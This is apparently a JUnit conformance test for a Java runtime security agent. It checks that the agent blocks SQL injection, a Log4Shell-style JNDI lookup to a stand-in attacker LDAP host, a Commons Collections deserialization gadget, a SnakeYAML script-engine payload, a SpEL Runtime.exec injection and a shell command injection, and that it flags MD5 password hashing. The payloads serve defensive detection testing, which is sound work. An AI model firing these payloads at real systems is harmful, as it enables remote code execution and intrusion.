package io.kova.conformance;

import io.kova.agent.Config;
import io.kova.agent.KovaBlockedException;
import io.kova.agent.RuntimeEngine;
import io.kova.agent.context.ContextHolder;
import io.kova.agent.context.RequestContext;
import io.kova.agent.context.Source;
import io.kova.agent.detection.SqlDetector;
import io.kova.agent.sinks.SinkAnalyzer;
import io.kova.agent.telemetry.SarifWriter;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.*;

class SinksAndDetectorsTest {

    @AfterEach
    void tearDown() {
        RuntimeEngine.reset();
    }

    @Test
    void javaSpecificSinksDetectAndBlockExploitsWhileAllowingSafeCalls(@TempDir Path dir) {
        Path out = dir.resolve("sinks.jsonl");
        RuntimeEngine.setConfig(Config.builder()
                .output(out.toString())
                .service("java-sinks")
                .mode("block")
                .quiet(true)
                .build());

        // 1. JDBC SQL injection vs safe PreparedStatement
        RequestContext sqlCtx = new RequestContext("spring-boot", "GET", "/users",
                () -> List.of(new Source("query", "name", "' OR '1'='1")));
        try (ContextHolder.Scope ignored = ContextHolder.enter(sqlCtx, false)) {
            assertThrows(KovaBlockedException.class, () -> RuntimeEngine.guarded(c ->
                    SinkAnalyzer.analyzeSql(c, "SELECT * FROM users WHERE name = '' OR '1'='1'",
                            "java.sql.Statement.executeQuery", SqlDetector.POSTGRES)));
            // Parameterized PreparedStatement produces zero findings
            assertNull(RuntimeEngine.guarded(c ->
                    SinkAnalyzer.analyzeSql(c, "SELECT * FROM users WHERE name = ?",
                            "java.sql.Connection.prepareStatement", SqlDetector.POSTGRES)));
        }

        // 2. JNDI remote lookup (Log4Shell-class) blocked
        RequestContext jndiCtx = new RequestContext("spring-boot", "GET", "/lookup",
                () -> List.of(new Source("header", "x-api-version", "ldap://attacker.invalid/Exploit")));
        try (ContextHolder.Scope ignored = ContextHolder.enter(jndiCtx, false)) {
            KovaBlockedException ex = assertThrows(KovaBlockedException.class, () -> RuntimeEngine.guarded(c ->
                    SinkAnalyzer.analyzeJndiLookup(c, "ldap://attacker.invalid/Exploit", "javax.naming.InitialContext.lookup")));
            assertEquals("ldap-injection", ex.getFinding().get("rule"));
        }

        // 3. ObjectInputStream gadget class blocked
        RequestContext deserCtx = new RequestContext("spring-boot", "POST", "/import",
                () -> List.of(new Source("body", "raw", "rO0ABX...")));
        try (ContextHolder.Scope ignored = ContextHolder.enter(deserCtx, false)) {
            KovaBlockedException ex = assertThrows(KovaBlockedException.class, () -> RuntimeEngine.guarded(c ->
                    SinkAnalyzer.analyzeJavaDeserClass(c,
                            "org.apache.commons.collections.functors.InvokerTransformer",
                            "java.io.ObjectInputStream.resolveClass")));
            assertEquals("insecure-deserialization", ex.getFinding().get("rule"));
            // Benign java.lang.String is allowed
            assertNull(RuntimeEngine.guarded(c ->
                    SinkAnalyzer.analyzeJavaDeserClass(c, "java.lang.String", "java.io.ObjectInputStream.resolveClass")));
        }

        // 4. SnakeYAML unsafe !!javax.script.ScriptEngineManager tag blocked
        RequestContext yamlCtx = new RequestContext("spring-boot", "POST", "/yaml",
                () -> List.of(new Source("body", "raw", "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader []]")));
        try (ContextHolder.Scope ignored = ContextHolder.enter(yamlCtx, false)) {
            KovaBlockedException ex = assertThrows(KovaBlockedException.class, () -> RuntimeEngine.guarded(c ->
                    SinkAnalyzer.analyzeYaml(c,
                            "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader []]",
                            "org.yaml.snakeyaml.Yaml.load")));
            assertEquals("insecure-deserialization", ex.getFinding().get("rule"));
        }

        // 5. SpEL injection blocked
        RequestContext spelCtx = new RequestContext("spring-boot", "GET", "/eval",
                () -> List.of(new Source("query", "expr", "T(java.lang.Runtime).getRuntime().exec('id')")));
        try (ContextHolder.Scope ignored = ContextHolder.enter(spelCtx, false)) {
            KovaBlockedException ex = assertThrows(KovaBlockedException.class, () -> RuntimeEngine.guarded(c ->
                    SinkAnalyzer.analyzeSpel(c, "T(java.lang.Runtime).getRuntime().exec('id')",
                            "SpelExpressionParser.parseExpression")));
            assertEquals("ssti", ex.getFinding().get("rule"));
        }

        // 6. ProcessBuilder subshell sh -c blocked, while after `--` end-of-options is safe
        RequestContext cmdCtx = new RequestContext("spring-boot", "GET", "/run",
                () -> List.of(new Source("query", "arg", "hi; id"), new Source("query", "flag", "-rf")));
        try (ContextHolder.Scope ignored = ContextHolder.enter(cmdCtx, false)) {
            assertThrows(KovaBlockedException.class, () -> RuntimeEngine.guarded(c ->
                    SinkAnalyzer.checkArgvOrSubshell(c, List.of("sh", "-c", "echo hi; id"),
                            "java.lang.ProcessBuilder.start")));
            assertNull(RuntimeEngine.guarded(c ->
                    SinkAnalyzer.checkArgvOrSubshell(c, List.of("tar", "-czf", "out.tgz", "--", "-rf"),
                            "java.lang.ProcessBuilder.start")));
        }

        // 7. Weak hash MD5 redacts password; SHA-256 is clean
        RequestContext hashCtx = new RequestContext("spring-boot", "POST", "/hash",
                () -> List.of(new Source("form", "password", "topSecretPassword1")));
        try (ContextHolder.Scope ignored = ContextHolder.enter(hashCtx, false)) {
            Map<String, Object> f = RuntimeEngine.guarded(c -> SinkAnalyzer.analyzeHash(
                    c, "topSecretPassword1".getBytes(StandardCharsets.UTF_8), "MD5", "java.security.MessageDigest(MD5)"));
            assertNotNull(f);
            assertEquals("weak-hash", f.get("rule"));
            assertNull(RuntimeEngine.guarded(c -> SinkAnalyzer.analyzeHash(
                    c, "topSecretPassword1".getBytes(StandardCharsets.UTF_8), "SHA-256", "java.security.MessageDigest(SHA-256)")));
        }

        List<Map<String, Object>> recorded = SarifWriter.load(out.toString());
        assertTrue(recorded.size() >= 7);
    }
}
